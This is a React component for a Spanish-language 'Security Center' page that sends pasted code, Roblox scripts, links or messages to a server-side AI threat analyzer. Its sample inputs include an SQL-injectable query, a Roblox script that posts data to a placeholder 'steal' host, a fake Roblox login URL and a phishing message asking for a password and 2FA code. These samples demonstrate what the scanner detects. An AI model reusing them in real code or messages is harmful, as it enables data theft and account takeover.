import React, { useEffect, useState } from 'react';
import {
  AlertTriangle,
  Check,
  CheckCircle2,
  Copy,
  Loader2,
  Shield,
  ShieldAlert,
  ShieldCheck,
  WifiOff,
} from 'lucide-react';
import { useOnlineStatus } from '../lib/useOnlineStatus';

interface ProtectionItem {
  id: string;
  label: string;
  active: boolean;
}

interface SecurityFinding {
  title: string;
  level: string;
  explanation: string;
  fix: string;
}

interface SecurityReport {
  riskScore: number;
  severity: string;
  verdict: string;
  findings: SecurityFinding[];
  safeVersion?: string;
  scannedAt: string;
}

type InputKind = 'code' | 'roblox' | 'url' | 'message';

const SAMPLE_SNIPPETS: Record<InputKind, string> = {
  code: 'const query = "SELECT * FROM users WHERE email = \'" + req.body.email + "\'";\ndb.execute(query);',
  roblox: 'require(482910482)\nlocal http = game:GetService("HttpService")\nhttp:PostAsync("https://ejemplo-malicioso.invalid/steal", "data")',
  url: 'https://robl0x-gratis-robux.example-login.invalid/claim-now',
  message: '¡Urgente! Tu cuenta será borrada hoy. Responde con tu contraseña y código de 6 dígitos para verificarla.',
};

export const SecurityCenter: React.FC = () => {
  const isOnline = useOnlineStatus();
  const [protections, setProtections] = useState<ProtectionItem[]>([]);
  const [inputType, setInputType] = useState<InputKind>('code');
  const [content, setContent] = useState('');
  const [scanning, setScanning] = useState(false);
  const [report, setReport] = useState<SecurityReport | null>(null);
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [copiedSafe, setCopiedSafe] = useState(false);

  useEffect(() => {
    if (!isOnline) return;
    let cancelled = false;
    fetch('/api/security/status')
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (!cancelled && data && Array.isArray(data.protections)) {
          setProtections(data.protections as ProtectionItem[]);
        }
      })
      .catch(() => {
        // Leave empty if unreachable
      });
    return () => {
      cancelled = true;
    };
  }, [isOnline]);

  if (!isOnline) {
    return (
      <section className="mt-8 rounded-xl border border-[#E2E8F0] dark:border-slate-800 bg-[#FFFFFF] dark:bg-slate-900 p-6">
        <div className="flex items-start gap-3">
          <div className="flex h-9 w-9 shrink-0 items-center justify-center rounded-lg border border-amber-400/35 bg-amber-400/10 text-amber-500 dark:text-amber-300">
            <WifiOff className="h-4 w-4" aria-hidden="true" />
          </div>
          <div>
            <h2 className="font-display text-base font-bold text-[#0F172A] dark:text-slate-100">
              Centro de Seguridad (con internet)
            </h2>
            <p className="mt-1 text-xs leading-relaxed text-[#475569] dark:text-slate-400">
              El escáner de código, scripts de Roblox, enlaces y mensajes se ejecuta en el servidor cuando vuelvas a tener conexión.
            </p>
          </div>
        </div>
      </section>
    );
  }

  const handleAnalyze = async () => {
    if (content.trim().length < 4) {
      setErrorMsg('Pega un código, script de Roblox, enlace o mensaje para analizar.');
      return;
    }
    setErrorMsg(null);
    setReport(null);
    setScanning(true);
    try {
      const res = await fetch('/api/security/analyze', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ content: content.trim(), inputType }),
      });
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data?.error || 'No se pudo completar el análisis.');
      }
      setReport(data as SecurityReport);
    } catch (err) {
      setErrorMsg(err instanceof Error ? err.message : 'Error al analizar.');
    } finally {
      setScanning(false);
    }
  };

  const severityTone = (sev: string) => {
    if (sev === 'Crítico' || sev === 'Alto') {
      return 'border-rose-500/40 bg-rose-500/10 text-rose-700 dark:text-rose-300';
    }
    if (sev === 'Medio') {
      return 'border-amber-500/40 bg-amber-500/10 text-amber-800 dark:text-amber-300';
    }
    return 'border-emerald-500/40 bg-emerald-500/10 text-emerald-700 dark:text-emerald-300';
  };

  return (
    <section className="mt-10 rounded-xl border border-[#E2E8F0] dark:border-slate-800 bg-[#FFFFFF] dark:bg-slate-900 p-6 sm:p-7">
      <div className="flex flex-wrap items-start justify-between gap-4 border-b border-[#E2E8F0] dark:border-slate-800 pb-5">
        <div>
          <p className="inline-flex items-center gap-1.5 text-xs font-semibold uppercase tracking-[0.12em] text-[#0284C7] dark:text-sky-400">
            <Shield className="h-3.5 w-3.5" aria-hidden="true" />
            Guardia IA
          </p>
          <h2 className="mt-1 font-display text-xl font-bold text-[#0F172A] dark:text-white">
            Centro de Seguridad Profesional
          </h2>
          <p className="mt-1 max-w-2xl text-sm text-[#475569] dark:text-slate-300">
            Tu página cuenta con defensas activas en el servidor y un analizador IA de
            razonamiento profundo para revisar código, scripts de Roblox, enlaces o
            mensajes sospechosos antes de usarlos.
          </p>
        </div>
      </div>

      {protections.length > 0 && (
        <div className="mt-5 grid grid-cols-1 gap-2.5 sm:grid-cols-2 lg:grid-cols-3">
          {protections.map((item) => (
            <div
              key={item.id}
              className="flex items-center gap-2.5 rounded-lg border border-[#E2E8F0] dark:border-slate-800 bg-[#F8FAFC] dark:bg-slate-950/60 px-3.5 py-2.5 text-xs"
            >
              {item.active ? (
                <ShieldCheck className="h-4 w-4 text-emerald-500 shrink-0" aria-hidden="true" />
              ) : (
                <AlertTriangle className="h-4 w-4 text-amber-500 shrink-0" aria-hidden="true" />
              )}
              <span className="font-medium text-[#0F172A] dark:text-slate-100">
                {item.label}
              </span>
            </div>
          ))}
        </div>
      )}

      {/* AI Security Scanner */}
      <div className="mt-6 rounded-xl border border-[#E2E8F0] dark:border-slate-800 bg-[#F8FAFC] dark:bg-slate-950/50 p-4 sm:p-5">
        <div className="flex flex-wrap items-center justify-between gap-2 mb-3">
          <h3 className="font-display text-sm font-bold text-[#0F172A] dark:text-white">
            Analizador de amenazas con IA
          </h3>
          <div className="flex flex-wrap gap-1.5">
            {(
              [
                { id: 'code', label: 'Código' },
                { id: 'roblox', label: 'Roblox Luau' },
                { id: 'url', label: 'Enlace' },
                { id: 'message', label: 'Mensaje' },
              ] as Array<{ id: InputKind; label: string }>
            ).map((tab) => (
              <button
                key={tab.id}
                type="button"
                onClick={() => {
                  setInputType(tab.id);
                  setReport(null);
                  setErrorMsg(null);
                }}
                className={`rounded-md px-2.5 py-1 text-xs font-medium cursor-pointer transition-colors ${
                  inputType === tab.id
                    ? 'bg-[#0284C7] text-white'
                    : 'border border-[#CBD5E1] dark:border-slate-700 bg-white dark:bg-slate-900 text-[#475569] dark:text-slate-300'
                }`}
              >
                {tab.label}
              </button>
            ))}
          </div>
        </div>

        <textarea
          value={content}
          onChange={(e) => setContent(e.target.value)}
          rows={4}
          placeholder="Pega aquí un código, script de Roblox Studio, enlace sospechoso o mensaje para auditarlo…"
          className="w-full rounded-lg border border-[#CBD5E1] dark:border-slate-700 bg-white dark:bg-slate-900 px-3 py-2.5 font-mono text-xs text-[#0F172A] dark:text-slate-100 placeholder:text-[#94A3B8] dark:placeholder:text-slate-500 focus:border-[#0284C7] focus:outline-none focus:ring-2 focus:ring-[#0284C7]/25 resize-y"
        />

        <div className="mt-3 flex flex-wrap items-center justify-between gap-2">
          <button
            type="button"
            onClick={() => setContent(SAMPLE_SNIPPETS[inputType])}
            className="text-xs font-medium text-[#0284C7] dark:text-sky-400 cursor-pointer hover:underline"
          >
            Probar con ejemplo de riesgo
          </button>

          <button
            type="button"
            disabled={scanning}
            onClick={handleAnalyze}
            className="inline-flex items-center gap-2 rounded-lg bg-[#0284C7] px-4 py-2 text-xs font-semibold text-white cursor-pointer hover:bg-[#0369A1] disabled:opacity-60 transition-colors"
          >
            {scanning ? (
              <>
                <Loader2 className="h-3.5 w-3.5 animate-spin" aria-hidden="true" />
                Analizando…
              </>
            ) : (
              <>
                <ShieldAlert className="h-3.5 w-3.5" aria-hidden="true" />
                Auditar con IA
              </>
            )}
          </button>
        </div>

        {errorMsg && (
          <p className="mt-3 rounded-lg border border-rose-500/35 bg-rose-500/10 px-3 py-2 text-xs text-rose-700 dark:text-rose-300">
            {errorMsg}
          </p>
        )}

        {report && (
          <div className="mt-4 space-y-3 border-t border-[#E2E8F0] dark:border-slate-800 pt-4">
            <div
              className={`flex flex-wrap items-center justify-between gap-3 rounded-lg border px-4 py-3 ${severityTone(report.severity)}`}
            >
              <div>
                <p className="text-xs font-semibold uppercase tracking-[0.08em]">
                  Nivel de riesgo: {report.severity}
                </p>
                <p className="mt-0.5 text-sm font-medium">{report.verdict}</p>
              </div>
              <span className="font-display text-2xl font-bold tabular-nums">
                {report.riskScore}/100
              </span>
            </div>

            {report.findings.length > 0 && (
              <div className="space-y-2">
                {report.findings.map((f, idx) => (
                  <div
                    key={`${f.title}-${idx}`}
                    className="rounded-lg border border-[#E2E8F0] dark:border-slate-800 bg-white dark:bg-slate-900 p-3 text-xs"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="font-semibold text-[#0F172A] dark:text-white flex items-center gap-1.5">
                        <CheckCircle2 className="h-3.5 w-3.5 text-sky-400 shrink-0" aria-hidden="true" />
                        {f.title}
                      </span>
                      <span className="font-mono text-[11px] text-[#64748B] dark:text-slate-400">
                        {f.level}
                      </span>
                    </div>
                    <p className="mt-1 text-[#475569] dark:text-slate-300">{f.explanation}</p>
                    <p className="mt-1 text-[#0284C7] dark:text-sky-300 font-medium">
                      Solución: {f.fix}
                    </p>
                  </div>
                ))}
              </div>
            )}

            {report.safeVersion && (
              <div>
                <div className="mb-1.5 flex items-center justify-between">
                  <p className="text-xs font-semibold text-[#0F172A] dark:text-slate-100">
                    Versión segura recomendada
                  </p>
                  <button
                    type="button"
                    onClick={async () => {
                      try {
                        await navigator.clipboard.writeText(report.safeVersion!);
                        setCopiedSafe(true);
                        window.setTimeout(() => setCopiedSafe(false), 2000);
                      } catch {
                        // Ignore clipboard failures
                      }
                    }}
                    className="inline-flex items-center gap-1 text-xs font-medium text-[#0284C7] dark:text-sky-400 cursor-pointer"
                  >
                    {copiedSafe ? (
                      <>
                        <Check className="h-3.5 w-3.5 text-emerald-400" aria-hidden="true" />
                        Copiado
                      </>
                    ) : (
                      <>
                        <Copy className="h-3.5 w-3.5" aria-hidden="true" />
                        Copiar código seguro
                      </>
                    )}
                  </button>
                </div>
                <pre className="max-h-56 overflow-auto rounded-lg border border-slate-800 bg-[#0B1220] p-3 font-mono text-xs text-emerald-200">
                  <code>{report.safeVersion}</code>
                </pre>
              </div>
            )}
          </div>
        )}
      </div>
    </section>
  );
};
